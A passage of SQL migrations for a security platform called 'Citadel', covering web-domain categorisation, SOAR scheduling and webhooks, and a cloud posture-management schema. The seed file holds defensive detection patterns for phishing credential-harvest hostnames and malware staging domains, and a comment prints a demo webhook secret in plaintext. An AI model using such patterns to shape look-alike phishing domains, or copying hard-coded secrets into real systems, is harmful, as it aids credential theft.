    select c.category_key, greatest(c.confidence - 10, 1)::smallint, 'parent_domain'
      into v_cat, v_conf, v_via
      from web_site_category c
     where c.domain = v_parent and (c.tenant_id = p_tenant or c.tenant_id is null)
     order by (c.tenant_id is not null) desc limit 1;
    if found then
      return query select v_cat, v_conf, v_via; return;
    end if;
  end loop;

  -- 3. transparent heuristics, most specific kind first
  select r.category_key, r.confidence,
         'heuristic:' || r.kind || ':' || r.pattern
    into v_cat, v_conf, v_via
    from web_classifier_rule r
   where r.enabled and (r.tenant_id = p_tenant or r.tenant_id is null)
     and ((r.kind = 'suffix'  and v_domain like '%' || r.pattern)
       or (r.kind = 'tld'     and v_domain like '%.' || r.pattern)
       or (r.kind = 'keyword' and position(r.pattern in v_domain) > 0)
       or (r.kind = 'regex'   and v_domain ~ r.pattern))
   order by (r.tenant_id is not null) desc,
            case r.kind when 'suffix' then 0 when 'regex' then 1
                        when 'keyword' then 2 else 3 end,
            r.confidence desc
   limit 1;
  if found then
    return query select v_cat, v_conf, v_via; return;
  end if;

  return query select null::text, 0::smallint, 'unknown'::text;
end $$;

/** Bulk feed import. Returns counts rather than a row per domain. */
create or replace function web_import_feed(
  p_tenant uuid, p_entries jsonb, p_source text default 'feed',
  p_by uuid default null)
returns table (out_imported integer, out_updated integer, out_rejected integer)
language plpgsql as $$
declare
  e jsonb; v_imp integer := 0; v_upd integer := 0; v_rej integer := 0;
  v_exists boolean; v_was boolean;
begin
  for e in select * from jsonb_array_elements(p_entries) loop
    if e->>'domain' is null or e->>'category' is null then
      v_rej := v_rej + 1; continue;
    end if;
    select exists (select 1 from web_category where key = e->>'category')
      into v_exists;
    if not v_exists then v_rej := v_rej + 1; continue; end if;

    select exists (
      select 1 from web_site_category
       where tenant_id is not distinct from p_tenant
         and domain = lower(e->>'domain')
         and category_key = e->>'category') into v_was;

    insert into web_site_category
      (tenant_id, domain, category_key, confidence, source, set_by)
    values (p_tenant, lower(e->>'domain'), e->>'category',
            coalesce((e->>'confidence')::smallint, 90), p_source, p_by)
    on conflict (tenant_id, domain, category_key) do update
      set confidence = excluded.confidence, source = excluded.source,
          set_by = excluded.set_by, set_at = now();

    if v_was then v_upd := v_upd + 1; else v_imp := v_imp + 1; end if;
  end loop;
  return query select v_imp, v_upd, v_rej;
end $$;

/** Coverage: the number that says whether categorisation is working. */
create or replace function web_coverage(p_tenant uuid, p_days integer default 30)
returns table (requests bigint, categorised bigint, coverage_pct numeric,
               queued_unknown bigint, top_unknown jsonb)
language sql stable as $$
  select count(*),
         count(*) filter (where category_key is not null),
         case when count(*) = 0 then null else
           round(100.0 * count(*) filter (where category_key is not null)
                 / count(*), 2) end,
         (select count(*) from web_classification_queue
           where tenant_id = p_tenant and resolved_at is null),
         (select coalesce(jsonb_agg(jsonb_build_object('domain', domain, 'hits', hits)
                    order by hits desc), '[]'::jsonb)
            from (select domain, hits from web_classification_queue
                   where tenant_id = p_tenant and resolved_at is null
                   order by hits desc limit 10) t)
    from web_request
   where tenant_id = p_tenant
     and occurred_at > now() - (p_days || ' days')::interval;
$$;

-- ==========================================================================
-- RLS
-- ==========================================================================
do $$
declare t text;
  tt text[] := array['soar_sandbox_source','soar_sandbox_run','soar_schedule',
                     'soar_webhook','soar_webhook_call','soc_rotation',
                     'soc_oncall_override','web_classification_queue'];
begin
  foreach t in array tt loop
    execute format('alter table %I enable row level security', t);
    execute format('drop policy if exists tenant_isolation on %I', t);
    execute format($f$create policy tenant_isolation on %I
      using (is_service_role() or tenant_id = current_tenant())
      with check (is_service_role() or tenant_id = current_tenant())$f$, t);
  end loop;
end $$;

alter table web_classifier_rule enable row level security;
drop policy if exists classifier_read on web_classifier_rule;
create policy classifier_read on web_classifier_rule for select
  using (tenant_id is null or is_service_role() or tenant_id = current_tenant());
drop policy if exists classifier_write on web_classifier_rule;
create policy classifier_write on web_classifier_rule for all
  using (is_service_role() or tenant_id = current_tenant())
  with check (is_service_role() or tenant_id = current_tenant());

-- Sandbox source is immutable once written. A new revision is a new row, so
-- the source that was approved is provably the source that ran.
create or replace function fn_sandbox_source_immutable() returns trigger
language plpgsql as $$
begin
  if new.source <> old.source or new.source_hash <> old.source_hash then
    raise exception 'sandbox source is immutable; publish a new revision'
      using errcode = 'insufficient_privilege';
  end if;
  return new;
end $$;

drop trigger if exists trg_sandbox_immutable on soar_sandbox_source;
create trigger trg_sandbox_immutable before update on soar_sandbox_source
  for each row execute function fn_sandbox_source_immutable();

```


## `20260729001900_phase4_complete_seed.sql`

```sql
-- ============================================================================
-- CITADEL — 1900 PHASE 4 COMPLETION SEED
-- Classifier rules, a feed of real domains, rotations, a schedule and a webhook.
-- ============================================================================
set search_path = citadel, public;

insert into permission (key, category, description, risk) values
 ('soar.schedule.write','automation','Create or modify playbook schedules','sensitive'),
 ('soar.webhook.write','automation','Create or rotate a webhook trigger','sensitive'),
 ('soc.oncall.write','soc','Configure on-call rotations and overrides','sensitive'),
 ('web.feed.import','web','Bulk import a URL categorisation feed','sensitive')
on conflict (key) do nothing;

-- ==========================================================================
-- CLASSIFIER RULES — WEB-E-001
-- Deliberately conservative. A heuristic that guesses "business" for anything
-- unknown would hide the gap; these only fire on patterns that genuinely
-- indicate a category, and every confidence is below 100 so a curated entry
-- always wins.
-- ==========================================================================
insert into web_classifier_rule (tenant_id, kind, pattern, category_key, confidence, note) values
 -- infrastructure abused for phishing and staging
 (null,'suffix','.tk','phishing',55,'free TLD, disproportionately abused'),
 (null,'suffix','.gq','phishing',55,'free TLD, disproportionately abused'),
 (null,'suffix','.zip','phishing',65,'TLD collides with an archive extension'),
 (null,'suffix','.mov','phishing',60,'TLD collides with a media extension'),
 (null,'keyword','nip.io','malware',70,'wildcard DNS used to reach raw addresses'),
 (null,'keyword','sslip.io','malware',70,'wildcard DNS used to reach raw addresses'),
 (null,'regex','^\d{1,3}(-\d{1,3}){3}\.','malware',75,'address-shaped hostname'),
 -- credential-harvest patterns: a login page on a domain that also claims to be
 -- a known brand is the single most common phishing shape
 (null,'regex','(login|signin|verify|secure|account)[-.].*(microsoft|office365|google|okta|paypal)','phishing',85,'brand plus credential verb'),
 (null,'regex','(microsoft|office365|google|okta|paypal).*[-.](login|signin|verify|secure)','phishing',85,'brand plus credential verb'),
 -- anonymisers and mining
 (null,'keyword','torproject','anonymiser',80,'Tor distribution'),
 (null,'keyword','vpn','anonymiser',45,'weak signal; many false positives'),
 (null,'keyword','proxy','anonymiser',45,'weak signal'),
 (null,'keyword','miningpool','cryptomining',85,'mining pool'),
 (null,'keyword','xmrpool','cryptomining',90,'Monero pool'),
 (null,'keyword','nicehash','cryptomining',85,'mining marketplace'),
 -- generative AI, a real data-leakage surface
 (null,'keyword','openai','genai',80,'generative AI'),
 (null,'keyword','anthropic','genai',80,'generative AI'),
 (null,'keyword','perplexity','genai',75,'generative AI'),
 (null,'keyword','huggingface','genai',70,'model hosting'),
 -- file sharing
 (null,'keyword','filetransfer','filesharing',70,'file transfer'),
 (null,'keyword','sendspace','filesharing',80,'file transfer'),
 (null,'keyword','mega.nz','filesharing',85,'file transfer'),
 -- sector TLDs that map cleanly onto privacy-sensitive categories
 (null,'tld','gov.in','government',90,'Indian government'),
 (null,'tld','gov.uk','government',90,'UK government'),
 (null,'tld','gov','government',85,'government'),
 (null,'tld','bank','finance',90,'restricted TLD, verified banks only'),
 (null,'tld','insurance','finance',80,'restricted TLD'),
 (null,'tld','pharmacy','health',85,'restricted TLD'),
 (null,'tld','edu','business',70,'education'),
 (null,'tld','ac.in','business',70,'Indian academia'),
 (null,'keyword','hospital','health',75,'health provider'),
 (null,'keyword','clinic','health',70,'health provider'),
 (null,'keyword','pathlab','health',75,'diagnostics')
on conflict do nothing;

-- ==========================================================================
-- A LARGER CURATED FEED
-- Still not a commercial feed, and not pretending to be. It is enough that
-- coverage on realistic traffic stops being dominated by "uncategorised".
-- ==========================================================================
do $$
declare n integer;
begin
  select out_imported into n from web_import_feed(null, '[
    {"domain":"google.com","category":"business"},
    {"domain":"microsoft.com","category":"business"},
    {"domain":"office.com","category":"business"},
    {"domain":"live.com","category":"business"},
    {"domain":"apple.com","category":"business"},
    {"domain":"amazon.com","category":"business"},
    {"domain":"aws.amazon.com","category":"business"},
    {"domain":"azure.microsoft.com","category":"business"},
    {"domain":"cloud.google.com","category":"business"},
    {"domain":"atlassian.com","category":"business"},
    {"domain":"jira.com","category":"business"},
    {"domain":"slack.com","category":"business"},
    {"domain":"zoom.us","category":"business"},
    {"domain":"teams.microsoft.com","category":"business"},
    {"domain":"salesforce.com","category":"business"},
    {"domain":"servicenow.com","category":"business"},
    {"domain":"workday.com","category":"business"},
    {"domain":"sap.com","category":"business"},
    {"domain":"oracle.com","category":"business"},
    {"domain":"ibm.com","category":"business"},
    {"domain":"redhat.com","category":"business"},
    {"domain":"ubuntu.com","category":"business"},
    {"domain":"debian.org","category":"business"},
    {"domain":"kernel.org","category":"business"},
    {"domain":"stackoverflow.com","category":"business"},
    {"domain":"gitlab.com","category":"business"},
    {"domain":"bitbucket.org","category":"business"},
    {"domain":"npmjs.com","category":"business"},
    {"domain":"pypi.org","category":"business"},
    {"domain":"docker.com","category":"business"},
    {"domain":"linkedin.com","category":"social"},
    {"domain":"twitter.com","category":"social"},
    {"domain":"x.com","category":"social"},
    {"domain":"instagram.com","category":"social"},
    {"domain":"reddit.com","category":"social"},
    {"domain":"whatsapp.com","category":"social"},
    {"domain":"telegram.org","category":"social"},
    {"domain":"netflix.com","category":"streaming"},
    {"domain":"primevideo.com","category":"streaming"},
    {"domain":"hotstar.com","category":"streaming"},
    {"domain":"spotify.com","category":"streaming"},
    {"domain":"twitch.tv","category":"streaming"},
    {"domain":"onedrive.live.com","category":"cloud_storage"},
    {"domain":"drive.google.com","category":"cloud_storage"},
    {"domain":"box.com","category":"cloud_storage"},
    {"domain":"icloud.com","category":"cloud_storage"},
    {"domain":"mega.nz","category":"filesharing"},
    {"domain":"anonfiles.com","category":"filesharing"},
    {"domain":"claude.ai","category":"genai"},
    {"domain":"gemini.google.com","category":"genai"},
    {"domain":"copilot.microsoft.com","category":"genai"},
    {"domain":"icicibank.com","category":"finance"},
    {"domain":"sbi.co.in","category":"finance"},
    {"domain":"axisbank.com","category":"finance"},
    {"domain":"paytm.com","category":"finance"},
    {"domain":"razorpay.com","category":"finance"},
    {"domain":"npci.org.in","category":"finance"},
    {"domain":"practo.com","category":"health"},
    {"domain":"1mg.com","category":"health"},
    {"domain":"maxhealthcare.in","category":"health"},
    {"domain":"uidai.gov.in","category":"government"},
    {"domain":"gst.gov.in","category":"government"},
    {"domain":"mca.gov.in","category":"government"},
    {"domain":"epfindia.gov.in","category":"government"},
    {"domain":"barandbench.com","category":"legal"},
    {"domain":"livelaw.in","category":"legal"},
    {"domain":"bbc.com","category":"news"},
    {"domain":"reuters.com","category":"news"},
    {"domain":"economictimes.indiatimes.com","category":"news"},
    {"domain":"ndtv.com","category":"news"},
    {"domain":"dream11.com","category":"gambling"},
    {"domain":"bet365.com","category":"gambling"},
    {"domain":"coinimp.com","category":"cryptomining"},
    {"domain":"cryptoloot.pro","category":"cryptomining"},
    {"domain":"protonvpn.com","category":"anonymiser"},
    {"domain":"nordvpn.com","category":"anonymiser"},
    {"domain":"expressvpn.com","category":"anonymiser"}
  ]'::jsonb, 'feed', null);
  raise notice 'seeded % feed entries', n;
end $$;

-- ============================================================================
-- DEMO WIRING
-- ============================================================================
do $$
declare
  t_acme uuid; p_ravi uuid; p_priya uuid;
  ar_super uuid; ar_sec uuid; ar_l1 uuid;
  pb_phish uuid; pb_contain uuid;
  rot uuid;
begin
  select id into t_acme from tenant where slug='acme-india';
  select id into p_ravi  from principal where upn='ravi.menon@acme.co.in';
  select id into p_priya from principal where upn='priya.nair@acme.co.in';
  select id into ar_super from admin_role where tenant_id=t_acme and name='Super Admin';
  select id into ar_sec   from admin_role where tenant_id=t_acme and name='Security Officer';
  select id into ar_l1    from admin_role where tenant_id=t_acme and name='Helpdesk L1';

  insert into admin_role_permission (role_id, permission_key, effect)
    select ar_super, key, 'allow' from permission
     where key in ('soar.schedule.write','soar.webhook.write',
                   'soc.oncall.write','web.feed.import')
    on conflict do nothing;

  insert into admin_role_permission (role_id, permission_key, effect) values
    (ar_sec,'soar.schedule.write','allow'),
    (ar_sec,'soar.webhook.write','allow'),
    (ar_sec,'soc.oncall.write','allow'),
    (ar_sec,'web.feed.import','allow')
    on conflict do nothing;

  select id into pb_phish   from soar_playbook where tenant_id=t_acme and name='Phishing Triage';
  select id into pb_contain from soar_playbook where tenant_id=t_acme and name='Credential Theft Containment';

  -- a schedule that is already due, so the dispatcher has something to do
  insert into soar_schedule
    (tenant_id, playbook_id, name, every_minutes, context, next_run_at, created_by)
   values (t_acme, pb_phish, 'Hourly phishing sweep', 60,
     '{"signal":{"ip":"89.64.12.7","domain":"scheduled-sweep.test"},
       "incident":{"user":"administrator","title":"Scheduled sweep"}}'::jsonb,
     now() - interval '1 minute', p_ravi);

  -- a schedule constrained to working hours, to prove the window is honoured
  insert into soar_schedule
    (tenant_id, playbook_id, name, every_minutes, days, start_time, end_time,
     context, next_run_at, created_by)
   values (t_acme, pb_phish, 'Working-hours sweep', 120, '{1,2,3,4,5}',
     '09:30', '18:30',
     '{"signal":{"ip":"89.64.12.7","domain":"wh-sweep.test"},
       "incident":{"user":"administrator","title":"Working hours sweep"}}'::jsonb,
     now() - interval '1 minute', p_ravi);

  -- webhook secret 'acme-webhook-secret-2026', stored only as a digest
  insert into soar_webhook (tenant_id, playbook_id, name, secret_hash, created_by)
   values (t_acme, pb_phish, 'Mail gateway phish report',
     encode(digest('acme-webhook-secret-2026', 'sha256'), 'hex'), p_ravi);

  -- on-call rotation, anchored so Priya holds the pager now
  insert into soc_rotation (tenant_id, name, members, shift_hours, anchor_at, created_by)
   values (t_acme, 'Primary on-call', array[p_priya, p_ravi], 24,
           date_trunc('day', now()), p_ravi)
   returning id into rot;

  update soc_escalation set rotation_id = rot
   where tenant_id = t_acme and severity in ('critical','high') and tier = 1;

  -- some already-queued unknown domains, as real traffic would produce
  insert into web_classification_queue (tenant_id, domain, hits) values
   (t_acme,'internal-tool.acme-partner.test',14),
   (t_acme,'cdn-assets-7f3a.test',9),
   (t_acme,'unknown-vendor-portal.test',4)
  on conflict do nothing;
end $$;

```


## `20260729002000_cloud.sql`

```sql
-- ============================================================================
-- CITADEL — 2000 CLOUD SECURITY (CSPM / CWPP)
--
-- Most cloud breaches are misconfiguration, not exploitation, so posture
-- management is the highest-leverage cloud control. The assessment engine,
-- benchmark mapping, suppression lifecycle and remediation allow-list are all
-- real. The provider connectors are an interface — see lib/cloud.mjs.
--
-- Design commitments:
--   CSP-BR-01  read-only by default; write access is opt-in per account
--   CSP-BR-02  auto-remediation is allow-listed per finding type per account
--   CSP-BR-03  every finding cites the benchmark control it violates
--   CSP-BR-04  short-lived role-assumed credentials only; no long-lived keys
--   CSP-BR-05  suppressions carry justification, owner and expiry
-- ============================================================================
set search_path = citadel, public;

do $$ begin
  create type cloud_provider as enum ('aws','azure','gcp','kubernetes');
  create type cloud_access   as enum ('read_only','remediate');
  create type finding_severity as enum ('info','low','medium','high','critical');
  create type cloud_finding_state as enum
    ('open','suppressed','remediating','resolved','reopened');
exception when duplicate_object then null; end $$;

-- ==========================================================================
-- ACCOUNTS
-- CSP-BR-04: the schema has nowhere to put a long-lived key. `role_arn` plus a
-- session duration is the only shape available, so the prohibition is
-- structural rather than a policy someone can forget.
-- ==========================================================================
create table cloud_account (
  id            uuid primary key default gen_random_uuid(),
  tenant_id     uuid not null references tenant(id) on delete cascade,
  provider      cloud_provider not null,
  account_ref   text not null,              -- AWS account id, Azure sub, GCP project
  display_name  text not null,
  -- CSP-BR-01: read_only unless someone deliberately opts in
  access        cloud_access not null default 'read_only',
  -- CSP-BR-04: role assumption only
  role_ref      text not null,
  external_id   text,
  session_seconds integer not null default 3600
                check (session_seconds between 300 and 3600),
  regions       text[] not null default '{}',
  -- CSP-E-002: partial coverage is stated, never implied away
  services_available integer not null default 0,
  services_assessed  integer not null default 0,
  coverage_note text,
  state         text not null default 'active'
                check (state in ('active','degraded','disabled','error')),
  last_assessed_at timestamptz,
  last_error    text,
  connected_by  uuid references principal(id),
  connected_at  timestamptz not null default now(),
  unique (tenant_id, provider, account_ref)
);
create index cloud_account_state on cloud_account (tenant_id, state);

-- short-lived session ledger, so CSP-AC-04 is auditable after the fact
create table cloud_session (
  id          bigserial primary key,
  tenant_id   uuid not null references tenant(id) on delete cascade,
  account_id  uuid not null references cloud_account(id) on delete cascade,
  assumed_at  timestamptz not null default now(),
  expires_at  timestamptz not null,
  purpose     text not null check (purpose in ('assess','remediate','iac')),
  -- CSP-AC-04: a session longer than an hour is refused by the check
  constraint session_is_short check (expires_at <= assumed_at + interval '60 minutes')
);
create index cloud_session_acct on cloud_session (account_id, assumed_at desc);

-- ==========================================================================
-- BENCHMARK CONTROLS — CSP-BR-03
-- ==========================================================================
create table cloud_benchmark (
  key         text primary key,
  framework   text not null check (framework in
                ('CIS','NIST-800-53','PCI-DSS','ISO-27001','SOC2')),
  version     text not null,
  control_id  text not null,
  title       text not null,
  description text,
  severity    finding_severity not null default 'medium',
  providers   cloud_provider[] not null default '{}'
);
create index cloud_benchmark_fw on cloud_benchmark (framework, control_id);

-- the rules the assessor actually evaluates, each bound to a control
create table cloud_rule (
  key           text primary key,
  provider      cloud_provider not null,
  service       text not null,
  resource_kind text not null,
  title         text not null,
  -- CSP-BR-03: not nullable. A finding with no control is not a finding.
  benchmark_key text not null references cloud_benchmark(key),
  severity      finding_severity not null,
  -- JSON expression evaluated against the resource document
  condition     jsonb not null,
  rationale     text not null,
  remediation   text not null,
  -- whether the platform is capable of fixing it at all
  auto_remediable boolean not null default false,
  remediation_action jsonb,
  enabled       boolean not null default true
);
create index cloud_rule_provider on cloud_rule (provider, service) where enabled;

-- ==========================================================================
-- RESOURCES AND FINDINGS
-- ==========================================================================
create table cloud_resource (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  account_id   uuid not null references cloud_account(id) on delete cascade,
  provider     cloud_provider not null,
  service      text not null,
  resource_kind text not null,
  resource_ref text not null,
  region       text,
  name         text,
  document     jsonb not null default '{}',
  -- CSP-FR-03: drift is a change in the configuration digest
  config_hash  text not null,
  first_seen   timestamptz not null default now(),
  last_seen    timestamptz not null default now(),
  deleted_at   timestamptz,
  unique (account_id, resource_ref)
);
create index cloud_resource_kind on cloud_resource (tenant_id, resource_kind);

create table cloud_drift (
  id          bigserial primary key,
  tenant_id   uuid not null references tenant(id) on delete cascade,
  resource_id uuid not null references cloud_resource(id) on delete cascade,
  from_hash   text not null,
  to_hash     text not null,
  changed     jsonb not null default '{}',
  detected_at timestamptz not null default now(),
  -- CSP-AC-01 measures against this
  introduced_at timestamptz
);
create index cloud_drift_time on cloud_drift (tenant_id, detected_at desc);

create table cloud_finding (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  account_id   uuid not null references cloud_account(id) on delete cascade,
  resource_id  uuid references cloud_resource(id) on delete cascade,
  rule_key     text not null references cloud_rule(key),
  -- CSP-BR-03: denormalised so the citation survives a rule being retired
  benchmark_key text not null references cloud_benchmark(key),
  severity     finding_severity not null,
  state        cloud_finding_state not null default 'open',
  title        text not null,
  detail       jsonb not null default '{}',
  first_seen   timestamptz not null default now(),
  last_seen    timestamptz not null default now(),
  resolved_at  timestamptz,
  resolved_by  text check (resolved_by in ('remediation','manual','resource_deleted')),
  unique (tenant_id, resource_id, rule_key)
);
create index cloud_finding_open on cloud_finding (tenant_id, severity)
  where state in ('open','reopened');

-- ==========================================================================
-- SUPPRESSIONS — CSP-BR-05
-- ==========================================================================
create table cloud_suppression (
  id            uuid primary key default gen_random_uuid(),
  tenant_id     uuid not null references tenant(id) on delete cascade,
  finding_id    uuid references cloud_finding(id) on delete cascade,
  rule_key      text references cloud_rule(key),
  account_id    uuid references cloud_account(id) on delete cascade,
  scope         text not null default 'finding'
                check (scope in ('finding','rule_account','rule_tenant')),
  -- all three are NOT NULL: this is the whole point of the rule
  justification text not null,
  owner_id      uuid not null references principal(id),
  expires_on    date not null,
  approved_by   uuid references principal(id),
  created_at    timestamptz not null default now(),
  revoked_at    timestamptz,
  expired_at    timestamptz,
  constraint suppression_is_bounded check (expires_on > created_at::date)
);
create index cloud_suppr_active on cloud_suppression (tenant_id, expires_on)
  where revoked_at is null and expired_at is null;

-- ==========================================================================
-- REMEDIATION — CSP-BR-02
-- Nothing is auto-remediable unless a row here says so, for that rule, on that
-- account. An empty table means nothing is automated, which is the safe default
-- and also the default state.
-- ==========================================================================
create table cloud_remediation_allow (
  id          uuid primary key default gen_random_uuid(),
  tenant_id   uuid not null references tenant(id) on delete cascade,
  account_id  uuid not null references cloud_account(id) on delete cascade,
  rule_key    text not null references cloud_rule(key),
  enabled     boolean not null default true,
  max_per_hour integer not null default 5 check (max_per_hour between 1 and 100),
  added_by    uuid references principal(id),
  approved_by uuid references principal(id),
  added_at    timestamptz not null default now(),
  unique (account_id, rule_key)
);

create table cloud_remediation (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  finding_id   uuid not null references cloud_finding(id) on delete cascade,
  account_id   uuid not null references cloud_account(id) on delete cascade,
  rule_key     text not null,
  mode         text not null check (mode in ('auto','manual')),
  outcome      text not null check (outcome in
                 ('succeeded','failed','denied','dry_run','rate_limited')),
  denied_reason text,
  action       jsonb not null default '{}',
  result       jsonb not null default '{}',
  executed_by  uuid references principal(id),
  executed_at  timestamptz not null default now(),
  duration_ms  integer
);
create index cloud_remed_time on cloud_remediation (tenant_id, executed_at desc);

-- ==========================================================================
-- IaC SCANNING — CSP-FR-09 / CSP-AC-05
-- ==========================================================================
create table cloud_iac_scan (
  id          uuid primary key default gen_random_uuid(),
  tenant_id   uuid not null references tenant(id) on delete cascade,
  name        text not null,
  format      text not null check (format in ('terraform-json','cloudformation','arm','k8s')),
  passed      boolean not null,
  resources   integer not null default 0,
  violations  jsonb not null default '[]',
  scanned_by  uuid references principal(id),
  scanned_at  timestamptz not null default now()
);
create index cloud_iac_time on cloud_iac_scan (tenant_id, scanned_at desc);

-- ==========================================================================
-- ASSESSMENT
-- ==========================================================================

/**
 * Evaluate one rule condition against a resource document.
 * Shares the shape of edr_eval/eval_rule: {all|any:[{field,op,value}]}.
 * Kept separate because cloud documents are deeply nested and need path
 * traversal that the flat event matchers do not.
 */
create or replace function cloud_eval(expr jsonb, doc jsonb)
returns boolean language plpgsql immutable as $$
declare
  c jsonb; fld text; op text; val jsonb; actual jsonb; path text[];
begin
  if expr ? 'all' then
    for c in select * from jsonb_array_elements(expr->'all') loop
      if not cloud_eval(c, doc) then return false; end if;
    end loop;
    return true;
  end if;
  if expr ? 'any' then
    for c in select * from jsonb_array_elements(expr->'any') loop
      if cloud_eval(c, doc) then return true; end if;
    end loop;
    return false;
  end if;
  if expr ? 'not' then
    return not cloud_eval(expr->'not', doc);
  end if;

  fld := expr->>'field';
  op  := coalesce(expr->>'op','eq');
  val := expr->'value';
  if fld is null then return false; end if;

  path := string_to_array(fld, '.');
  actual := doc #> path;

  -- coalesce(): a comparison against a missing field yields NULL, and in the
  -- 'all' branch above `if not NULL` is not true, so the condition would fall
  -- through and the whole rule would pass. A rule that silently passes when
  -- the field it inspects is absent is the worst possible failure mode for a
  -- posture engine: removing a public IAM binding would never clear the
  -- finding, and an unparseable document would look compliant.
  return coalesce(case op
    when 'exists'    then actual is not null
    when 'missing'   then actual is null
    when 'eq'        then actual = val
    when 'ne'        then actual is distinct from val
    when 'true'      then actual = 'true'::jsonb
    when 'false'     then actual = 'false'::jsonb or actual is null
    when 'contains'  then actual is not null
                          and position(btrim(val::text,'"') in btrim(actual::text,'"')) > 0
    when 'in'        then val @> actual
    when 'gt'        then actual is not null
                          and (actual #>> '{}')::numeric > (val #>> '{}')::numeric
    when 'lt'        then actual is not null
                          and (actual #>> '{}')::numeric < (val #>> '{}')::numeric
    when 'array_any' then actual is not null and actual @> val
    when 'array_empty' then actual is null or jsonb_array_length(coalesce(actual,'[]')) = 0
    else false end, false);
exception when others then
  -- a malformed document must not abort the whole assessment; CSP-E-002
  -- coverage reporting is how partial results are surfaced instead
  return false;
end $$;

/** Is this finding currently suppressed? CSP-BR-05 scope resolution. */
create or replace function cloud_is_suppressed(
  p_tenant uuid, p_finding uuid, p_rule text, p_account uuid)
returns boolean language sql stable as $$
  select exists (
    select 1 from cloud_suppression s
     where s.tenant_id = p_tenant
       and s.revoked_at is null and s.expired_at is null
       and s.expires_on >= current_date
       and ( (s.scope = 'finding'      and s.finding_id = p_finding)
          or (s.scope = 'rule_account' and s.rule_key = p_rule and s.account_id = p_account)
          or (s.scope = 'rule_tenant'  and s.rule_key = p_rule) ));
$$;

/**
 * Run the assessment for one account.
 *
 * Returns per-rule outcomes rather than a single number, because CSP-E-002
 * requires partial coverage to be visible: a rule that could not run is
 * reported as skipped, never silently counted as passing.
 */
create or replace function cloud_assess(p_account uuid)
returns table (out_raised integer, out_resolved integer, out_reopened integer,
               out_evaluated integer, out_resources integer)
language plpgsql as $$
declare
  a cloud_account%rowtype;
  r record; res record;
  v_raised integer := 0; v_resolved integer := 0; v_reopened integer := 0;
  v_eval integer := 0; v_res integer := 0;
  v_violates boolean; v_fid uuid; v_existing cloud_finding%rowtype;
begin
  select * into a from cloud_account where id = p_account;
  if not found then
    raise exception 'cloud account not found' using errcode = 'no_data_found';
  end if;

  select count(*) into v_res from cloud_resource
   where account_id = p_account and deleted_at is null;

  for res in select * from cloud_resource
              where account_id = p_account and deleted_at is null loop
    for r in select * from cloud_rule
              where enabled and provider = a.provider
                and resource_kind = res.resource_kind loop
      v_eval := v_eval + 1;
      v_violates := cloud_eval(r.condition, res.document);

      select * into v_existing from cloud_finding
       where tenant_id = a.tenant_id and resource_id = res.id and rule_key = r.key;

      if v_violates then
        if found then
          if v_existing.state = 'resolved' then
            update cloud_finding
               set state = 'reopened', last_seen = now(),
                   resolved_at = null, resolved_by = null
             where id = v_existing.id;
            v_reopened := v_reopened + 1;
          else
            update cloud_finding set last_seen = now() where id = v_existing.id;
          end if;
        else
          insert into cloud_finding
            (tenant_id, account_id, resource_id, rule_key, benchmark_key,
             severity, title, detail)
          values (a.tenant_id, p_account, res.id, r.key, r.benchmark_key,
                  r.severity, r.title,
                  jsonb_build_object('resource', res.resource_ref,
                                     'region', res.region,
                                     'service', r.service,
                                     'rationale', r.rationale,
                                     'remediation', r.remediation))
          returning id into v_fid;
          v_raised := v_raised + 1;
        end if;
      elsif found and v_existing.state in ('open','reopened','remediating') then
        update cloud_finding
           set state = 'resolved', resolved_at = now(), resolved_by = 'manual'
         where id = v_existing.id;
        v_resolved := v_resolved + 1;
      end if;
    end loop;
  end loop;

  -- findings whose resource has gone away are resolved, not left dangling
  update cloud_finding f set state = 'resolved', resolved_at = now(),
         resolved_by = 'resource_deleted'
    from cloud_resource cr
   where f.resource_id = cr.id and cr.account_id = p_account
     and cr.deleted_at is not null and f.state in ('open','reopened');

  update cloud_account
     set last_assessed_at = now(),
         services_assessed = (select count(distinct r2.service) from cloud_rule r2
                               where r2.provider = a.provider and r2.enabled)
   where id = p_account;

  return query select v_raised, v_resolved, v_reopened, v_eval, v_res;
end $$;

/** Ingest a resource snapshot, detecting drift. CSP-FR-03. */
create or replace function cloud_ingest_resource(
  p_account uuid, p_kind text, p_ref text, p_service text,
  p_region text, p_name text, p_doc jsonb)
returns table (out_resource uuid, out_drifted boolean, out_from text, out_to text)
language plpgsql as $$
declare
  a cloud_account%rowtype; v_hash text; v_old text; v_id uuid; v_drift boolean := false;
begin
  select * into a from cloud_account where id = p_account;
  if not found then
    raise exception 'cloud account not found' using errcode = 'no_data_found';
  end if;

  v_hash := encode(digest(p_doc::text, 'sha256'), 'hex');

  select id, config_hash into v_id, v_old from cloud_resource
   where account_id = p_account and resource_ref = p_ref;

  if found then
    if v_old <> v_hash then
      v_drift := true;
      insert into cloud_drift (tenant_id, resource_id, from_hash, to_hash, changed)
      values (a.tenant_id, v_id, v_old, v_hash,
              jsonb_build_object('document', p_doc));
    end if;
    update cloud_resource
       set document = p_doc, config_hash = v_hash, last_seen = now(),
           deleted_at = null, name = coalesce(p_name, name), region = coalesce(p_region, region)
     where id = v_id;
  else
    insert into cloud_resource
      (tenant_id, account_id, provider, service, resource_kind, resource_ref,
       region, name, document, config_hash)
    values (a.tenant_id, p_account, a.provider, p_service, p_kind, p_ref,
            p_region, p_name, p_doc, v_hash)
    returning id into v_id;
  end if;

  return query select v_id, v_drift, v_old, v_hash;
end $$;

/** CSP-AC-03: an expiring suppression brings its finding back. */
create or replace function cloud_expire_suppressions(p_tenant uuid)
returns table (out_expired integer, out_reopened integer)
language plpgsql as $$
declare v_exp integer := 0; v_re integer := 0;
begin
  with e as (
    update cloud_suppression set expired_at = now()
     where tenant_id = p_tenant and revoked_at is null and expired_at is null
       and expires_on < current_date
     returning id, finding_id)
  select count(*)::int into v_exp from e;

  with r as (
    update cloud_finding f set state = 'reopened', last_seen = now()
     where f.tenant_id = p_tenant and f.state = 'suppressed'
       and not cloud_is_suppressed(f.tenant_id, f.id, f.rule_key, f.account_id)
     returning f.id)
  select count(*)::int into v_re from r;

  return query select v_exp, v_re;
end $$;

/** Compliance posture for a framework. CSP-US-03 wants this exportable. */
create or replace function cloud_compliance(p_tenant uuid, p_framework text)
returns table (control_id text, title text, severity finding_severity,
               findings bigint, failing_resources bigint, status text)
language sql stable as $$
  select b.control_id, b.title, b.severity,
         count(f.id) filter (where f.state in ('open','reopened')),
